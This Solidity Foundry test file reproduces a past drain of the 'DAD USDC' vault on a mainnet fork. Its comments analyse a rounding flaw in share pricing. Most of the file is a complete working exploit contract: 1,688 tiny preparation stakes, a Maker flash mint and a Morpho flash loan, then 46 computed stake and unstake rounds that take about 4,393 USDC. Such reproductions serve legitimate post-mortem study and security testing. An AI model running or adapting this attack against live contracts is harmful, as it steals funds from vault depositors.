// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 4,393.20 USDC (99.85% of the vault)
// Attacker : https://etherscan.io/address/0x4f1d752bd716c498f7ea3fd404001c8888ac1de2
// Attack Contract : https://etherscan.io/address/0xb3b637ccb6a19df9045028500c296de98459a31d
// Vulnerable Contract : https://etherscan.io/address/0xe3a6c116bee3aa23431dbe35d9182338ca4e6bfc (vault, a diamond proxy)
// Attack Tx : https://etherscan.io/tx/0x0f76f21292a8ca35348898cfb52b2385993de30d5884d9534e82e2f8d77f4ce5
// First of the 17 preparation Txs : https://etherscan.io/tx/0xfdbc813a51bbd17deceb6e71a30da1f9d46c84cf62a11d6389021850345b2d30

// @Info
// stake() : facet 0x5f3D9Ca3663Ac5eef94bF881d1A591A2995957bD (not verified)
// unstake() : facet 0xB013d9D3290D2B0c1B8E972057250016715f5818 (not verified)
// Share token : 0xf2ed604E0AC3a52b81EEA7327F2196eC9474BF29 ("DAD USDC", not verified)

// @Analysis
//
// The bytecode of both facets computes shares in two steps, and both steps round down:
//
//   stableCoinPrice()          = totalSupply * 1e6 / totalDeposit        (1e6 because USDC has 6 decimals)
//   calculatePoolTokens(usdc)  = usdc * stableCoinPrice() / 1e6
//
// stake(usdc) mints calculatePoolTokens(usdc) shares and unstake(usdc) burns calculatePoolTokens(usdc) shares. Rounding
// down is right when minting but wrong when burning. More important, the intermediate price has only six digits. When
// it falls from 968,411 to 968,410, one share buys about one millionth more USDC, and a millionth of a 560 million
// USDC stake is 578 USDC.
//
// The price can be made to fall like that by staking. Write k for the price and rem for the remainder of the division,
// so totalSupply * 1e6 = k * totalDeposit + rem. A stake of a mints a * k / 1e6 shares and loses the fraction
// frac = a * k % 1e6. After it, totalSupply * 1e6 = k * totalDeposit + rem - frac. If frac > rem, the price is k - 1.
// The staker then unstakes with the same shares and gets a / (k - 1) more units than were staked.
//
// Attack steps:
//   1. Preparation. At the start rem is 1,686,398,842, far above the largest possible frac of 999,999. Every stake of
//      95 units (0.000095 USDC) mints 91 shares instead of 91.999045, which lowers rem by 999,045. After 1,688 of these
//      stakes rem is 10,882. The attacker sent them in 17 transactions, blocks 26710144 to 26710167, for 0.16 USDC.
//   2. Flash mint 500M DAI, change it to USDC in the Maker PSM (no fee) and flash borrow 60M USDC from Morpho.
//   3. 46 times: stake about 560M USDC, then unstake slightly more for exactly the shares just minted. The other
//      holders' shares do not change while their USDC shrinks, so the price k rises each round and the gain per round
//      falls, from 578.26 USDC to 1.02 USDC.
//   4. Repay Morpho and Maker. (The attacker then sold the USDC for 2.765 ETH. That sale is left out here.)
//
// The amounts are not copied from the attack transaction. The attacker sent 46 pairs of numbers found off-chain. This
// PoC derives the number of preparation stakes and every amount from the state of the vault (see _nextAmounts). It
// lands on slightly better numbers, so after 46 rounds it takes 4,393.205732 USDC, 0.002393 USDC more than the attacker.

interface IDadUSDC {
    function balanceOf(
        address account
    ) external view returns (uint256);
    function transfer(
        address to,
        uint256 amount
    ) external returns (bool);
    function approve(
        address spender,
        uint256 amount
    ) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IDadVault {
    function stake(
        uint256 amount
    ) external returns (uint256 shares);
    function unstake(
        uint256 amount
    ) external returns (uint256 received);
    function totalDeposit() external view returns (uint256);
    function stableCoinPrice() external view returns (uint256);
}

interface IDadDssFlash {
    function flashLoan(
        address receiver,
        address token,
        uint256 amount,
        bytes calldata data
    ) external returns (bool);
}

interface IDadLitePsm {
    function buyGem(
        address usr,
        uint256 gemAmt
    ) external returns (uint256 daiInWad);
    function sellGem(
        address usr,
        uint256 gemAmt
    ) external returns (uint256 daiOutWad);
}

interface IDadMorpho {
    function flashLoan(
        address token,
        uint256 assets,
        bytes calldata data
    ) external;
}

interface IDadUniswapV2Router {
    function swapETHForExactTokens(
        uint256 amountOut,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable returns (uint256[] memory amounts);
}

contract DadUSDC_exp is BaseTestWithBalanceLog {
    // One block before the first preparation transaction. Nobody else touched the vault until the attack in 26710167.
    uint256 blocknumToForkFrom = 26_710_144 - 1;

    IDadUSDC constant USDC = IDadUSDC(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IDadUSDC constant SHARE = IDadUSDC(0xf2ed604E0AC3a52b81EEA7327F2196eC9474BF29);
    IDadVault constant VAULT = IDadVault(0xE3a6c116BeE3aA23431dBE35d9182338cA4e6bfc);

    // Read from the trace and receipt of the attack transaction.
    uint256 constant ORIGINAL_LOSS = 4_393_203_339;

    function setUp() public {
        vm.createSelectFork("mainnet", blocknumToForkFrom);
        fundingToken = address(USDC);
        vm.label(address(USDC), "USDC");
        vm.label(address(SHARE), "DAD USDC");
        vm.label(address(VAULT), "DAD USDC vault");
        vm.label(0x6B175474E89094C44Da98b954EedeAC495271d0F, "DAI");
        vm.label(0x60744434d6339a6B27d73d9Eda62b6F66a0a04FA, "Maker DssFlash");
        vm.label(0xf6e72Db5454dd049d0788e411b06CfAF16853042, "Maker LitePSM");
        vm.label(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb, "Morpho");
    }

    function testExploit() public balanceLog {
        DadUSDCAttack attack = new DadUSDCAttack();

        // Step 1. In batches of 100 stakes, as the attacker did, so that each batch fits in one transaction.
        attack.buyPreparationMoney{value: 0.001 ether}();
        while (attack.prepare(100)) {}
        emit log_named_uint("Preparation stakes", attack.preparationStakes());

        uint256 usdcBefore = USDC.balanceOf(address(VAULT));
        uint256 supplyBefore = SHARE.totalSupply();
        // The same state the attacker had reached when the attack transaction started.
        assertEq(attack.preparationStakes(), 1688, "number of preparation stakes");
        assertEq(supplyBefore, 4_260_954_690, "share supply before the attack");
        assertEq(usdcBefore, 4_399_944_638, "vault USDC before the attack");

        // Steps 2 to 4.
        attack.attack();

        uint256 loss = usdcBefore - USDC.balanceOf(address(VAULT));
        uint256 profit = USDC.balanceOf(address(this));
        emit log_named_decimal_uint("Vault loss USDC", loss, 6);
        assertEq(SHARE.totalSupply(), supplyBefore, "no share was created or destroyed");
        assertEq(profit, loss, "everything the vault lost is profit");
        assertGe(loss, ORIGINAL_LOSS, "at least the original loss");
        assertApproxEqAbs(loss, ORIGINAL_LOSS, 0.01e6, "within one cent of the original loss");
    }
}

contract DadUSDCAttack {
    IDadUSDC constant USDC = IDadUSDC(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IDadUSDC constant DAI = IDadUSDC(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IDadUSDC constant SHARE = IDadUSDC(0xf2ed604E0AC3a52b81EEA7327F2196eC9474BF29);
    IDadVault constant VAULT = IDadVault(0xE3a6c116BeE3aA23431dBE35d9182338cA4e6bfc);
    IDadDssFlash constant DSS_FLASH = IDadDssFlash(0x60744434d6339a6B27d73d9Eda62b6F66a0a04FA);
    IDadLitePsm constant PSM = IDadLitePsm(0xf6e72Db5454dd049d0788e411b06CfAF16853042);
    IDadMorpho constant MORPHO = IDadMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IDadUniswapV2Router constant ROUTER = IDadUniswapV2Router(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    uint256 constant ONE = 1e6; // 10 ** USDC decimals, the precision of stableCoinPrice()
    uint256 constant DAI_LOAN = 500_000_000e18; // the ceiling of Maker's flash mint
    uint256 constant MORPHO_LOAN = 60_000_000e6;
    uint256 constant ROUNDS = 46;

    address immutable owner = msg.sender;
    uint256 public preparationStakes;

    receive() external payable {}

    // The preparation costs a few cents, paid out of the attacker's own pocket.
    function buyPreparationMoney() external payable {
        (uint256 amount, uint256 count) = _preparationPlan();
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = address(USDC);
        ROUTER.swapETHForExactTokens{value: msg.value}(amount * count, path, address(this), block.timestamp);
        USDC.approve(address(VAULT), type(uint256).max);
    }

    // Returns false when there is nothing left to prepare.
    function prepare(
        uint256 maxStakes
    ) external returns (bool) {
        (uint256 amount, uint256 count) = _preparationPlan();
        if (count == 0) return false;
        if (count > maxStakes) count = maxStakes;
        for (uint256 i = 0; i < count; i++) {
            VAULT.stake(amount);
        }
        preparationStakes += count;
        return true;
    }

    // Among the stakes of up to 100 units, take the one that loses the largest fraction of a share to rounding.
    function _preparationPlan() internal view returns (uint256 amount, uint256 count) {
        uint256 scaledSupply = SHARE.totalSupply() * ONE;
        uint256 price = scaledSupply / VAULT.totalDeposit();
        uint256 largestFrac;
        for (uint256 a = 1; a <= 100; a++) {
            uint256 frac = a * price % ONE;
            if (frac > largestFrac) (amount, largestFrac) = (a, frac);
        }
        count = scaledSupply % VAULT.totalDeposit() / largestFrac;
    }

    function attack() external {
        DSS_FLASH.flashLoan(address(this), address(DAI), DAI_LOAN, "");
        USDC.transfer(owner, USDC.balanceOf(address(this)));
    }

    // Maker flash mint callback
    function onFlashLoan(
        address,
        address,
        uint256 amount,
        uint256,
        bytes calldata
    ) external returns (bytes32) {
        uint256 usdcFromPsm = amount / 1e12;
        DAI.approve(address(PSM), amount);
        PSM.buyGem(address(this), usdcFromPsm);

        MORPHO.flashLoan(address(USDC), MORPHO_LOAN, "");

        USDC.approve(address(PSM), usdcFromPsm);
        PSM.sellGem(address(this), usdcFromPsm);
        DAI.approve(address(DSS_FLASH), amount);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    // Morpho flash loan callback
    function onMorphoFlashLoan(
        uint256 assets,
        bytes calldata
    ) external {
        uint256 capital = USDC.balanceOf(address(this));
        for (uint256 i = 0; i < ROUNDS; i++) {
            (uint256 stakeAmount, uint256 unstakeAmount) = _nextAmounts(capital);
            VAULT.stake(stakeAmount);
            // The price is now one lower, so the shares just minted are worth more USDC than they cost.
            VAULT.unstake(unstakeAmount);
        }
        USDC.approve(address(MORPHO), assets);
    }

    // Finds the amounts of one round. With k the current price, the round has to
    //   (a) lose a larger fraction than the current remainder, so that the price becomes k - 1,
    //   (b) burn exactly the shares it minted,
    //   (c) leave a remainder below 1e6 behind, so that (a) is possible again in the next round.
    function _nextAmounts(
        uint256 capital
    ) internal view returns (uint256 stakeAmount, uint256 unstakeAmount) {
        uint256 scaledSupply = SHARE.totalSupply() * ONE;
        uint256 deposit = VAULT.totalDeposit();
        uint256 k = scaledSupply / deposit;
        uint256 rem = scaledSupply % deposit;

        // (c) A deposit of scaledSupply / nextK leaves the remainder scaledSupply % nextK. Start from the largest gain
        // the capital allows and step down until that remainder is small enough.
        uint256 maxGain = (capital - ONE) / (k - 1);
        uint256 nextK = scaledSupply / (deposit - maxGain);
        while (scaledSupply % nextK >= 990_000) {
            nextK--;
        }
        uint256 gain = deposit - scaledSupply / nextK;

        // (a) and (b) The gain needs a stake of gain * (k - 1), plus the few units that give a suitable fraction.
        uint256 base = gain * (k - 1);
        stakeAmount = base;
        uint256 frac = stakeAmount * k % ONE;
        while (frac <= rem || frac < stakeAmount - base) {
            stakeAmount++;
            frac = stakeAmount * k % ONE;
        }
        unstakeAmount = stakeAmount + gain;
    }
}
